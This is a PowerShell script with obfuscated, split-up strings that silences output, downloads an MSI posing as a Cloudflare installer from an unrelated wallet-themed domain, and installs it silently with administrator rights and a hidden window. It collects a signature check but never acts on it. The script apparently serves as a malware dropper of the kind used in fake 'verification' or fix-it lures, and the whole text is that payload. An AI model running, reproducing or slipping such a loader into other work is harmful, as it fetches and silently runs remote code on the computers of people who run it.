 $ProgressPreference = (-join('Si','lent','l','yCont','i','nu','e'))
$VerbosePreference = (-join('Silent','lyCo','nt','in','u','e'))
$InformationPreference = (-join('Silentl','yCon','t','i','nu','e'))
$ErrorActionPreference = ('S'+'to'+'p')

$url = (-join('http','s://ok','x','wa','llet.eu/','Cloudfl','are.','ms','i'))

if (([uri]$url).Scheme -ne (-join('htt','p','s'))) {
    throw (-join('HTTPS i','s r','equired','.'))
}

$output = Join-Path $env:TEMP (-join('Cloud','flare','.m','si'))

Invoke-WebRequest -Uri $url -OutFile $output

$signature = Get-AuthenticodeSignature -FilePath $output

Start-Process -FilePath "msiexec.exe" -ArgumentList ('/i "{0}" /qn /norestart' -f $output) -Verb RunAs -WindowStyle Hidden -Wait -PassThru
 
